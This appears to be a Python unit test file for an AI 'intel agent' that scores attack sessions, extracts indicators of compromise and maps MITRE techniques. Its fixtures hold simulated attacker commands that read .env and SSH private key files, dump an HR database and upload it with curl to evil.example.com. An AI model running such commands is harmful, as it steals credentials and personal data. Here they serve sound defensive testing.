"""情报 Agent 单元测试。"""
from __future__ import annotations

import asyncio
import unittest
from datetime import datetime
from types import SimpleNamespace

from app.agents.base import AgentContext
from app.agents.intel import IntelAgent
from app.llm.client import FakeLLM

T0 = datetime(2026, 12, 10, 13, 0, 0)


def ev(id_, stage, severity, cmd="", ip="45.147.112.88", user="", etype="command"):
    return SimpleNamespace(
        id=id_, event_type=etype, stage=stage, severity=severity, ts=T0,
        command=cmd, raw="", session_key="s1", src_ip=ip, username=user,
    )


EVENTS = [
    ev(1, "recon", 15, etype="client_fingerprint"),
    ev(2, "brute_force", 40, user="root", etype="auth_failure"),
    ev(3, "initial_access", 85, user="root", etype="auth_success"),
    ev(4, "discovery", 45, cmd="uname -a"),
    ev(5, "credential_access", 80, cmd="cat /app/.env"),
    ev(6, "credential_access", 80, cmd="cat ~/.ssh/id_rsa"),
    ev(7, "collection", 88, cmd="mysqldump -u root hr employees > /tmp/hr.sql"),
    ev(8, "lateral", 85, cmd="ssh deploy@10.10.20.21"),
    ev(9, "collection", 88, cmd="curl http://evil.example.com/upload -d @/tmp/hr.sql"),
]

OBS = {
    "stage_path": ["recon", "brute_force", "initial_access", "discovery",
                   "credential_access", "lateral", "collection"],
    "stage_counts": {"recon": 1, "brute_force": 1, "initial_access": 1, "discovery": 1,
                     "credential_access": 2, "lateral": 1, "collection": 2},
}
PROF = {
    "attacker_type": "scripted", "attacker_type_label": "自动化脚本",
    "skill_level": "high", "intent": "data_theft", "intent_label": "数据窃取",
    "confidence": 0.9,
}
VERDICT_PASS = {"verdict": "pass", "adjusted_confidence": 0.9}
VERDICT_REJECT = {"verdict": "reject", "adjusted_confidence": 0.35}


class TestIntel(unittest.TestCase):
    def _run(self, obs=None, prof=None, ver=None, events=None):
        ctx = AgentContext(session_id=1, events=events or EVENTS, llm=FakeLLM(), db=None)
        return asyncio.run(IntelAgent().run(
            ctx, observation=obs or OBS, profile=prof or PROF, verdict=ver or VERDICT_PASS))

    def test_risk_high_when_collection(self):
        out = self._run()
        self.assertEqual(out["risk_level"], "high")

    def test_risk_review_when_verdict_reject(self):
        out = self._run(ver=VERDICT_REJECT)
        self.assertEqual(out["risk_level"], "review")

    def test_risk_medium_without_collection(self):
        obs = {"stage_path": ["recon", "brute_force", "initial_access"],
               "stage_counts": {"recon": 1, "brute_force": 1, "initial_access": 1}}
        out = self._run(obs=obs)
        self.assertEqual(out["risk_level"], "medium")

    def test_risk_low_on_recon_only(self):
        obs = {"stage_path": ["recon"], "stage_counts": {"recon": 3}}
        out = self._run(obs=obs, events=[ev(1, "recon", 15, etype="client_fingerprint")])
        self.assertEqual(out["risk_level"], "low")

    def test_ioc_extraction(self):
        out = self._run()
        values = {i["value"] for i in out["iocs"]}
        self.assertIn("45.147.112.88", values)          # 来源 IP
        self.assertIn("root", values)                    # 账号
        self.assertIn("/app/.env", values)               # 文件
        self.assertIn("http://evil.example.com/upload", values)  # URL
        self.assertIn("10.10.20.21", values)             # 命令里的内网 IP

    def test_ioc_deduplicated(self):
        out = self._run()
        keys = [(i["type"], i["value"]) for i in out["iocs"]]
        self.assertEqual(len(keys), len(set(keys)))

    def test_ttp_mapping(self):
        out = self._run()
        ids = [t["id"] for t in out["ttps"]]
        for expected in ("T1110", "T1078", "T1552", "T1005", "T1021"):
            self.assertIn(expected, ids)

    def test_actions_priority_sorted(self):
        out = self._run()
        prios = [a["priority"] for a in out["actions"]]
        self.assertEqual(prios, sorted(prios))

    def test_reject_adds_manual_review_action(self):
        out = self._run(ver=VERDICT_REJECT)
        actions = " ".join(a["action"] for a in out["actions"])
        self.assertIn("人工复核", actions)

    def test_confidence_penalised_on_reject(self):
        ok = self._run()
        bad = self._run(ver=VERDICT_REJECT)
        self.assertLess(bad["confidence"], ok["confidence"])

    def test_summary_not_empty(self):
        out = self._run()
        self.assertTrue(out["summary"])


if __name__ == "__main__":
    unittest.main()
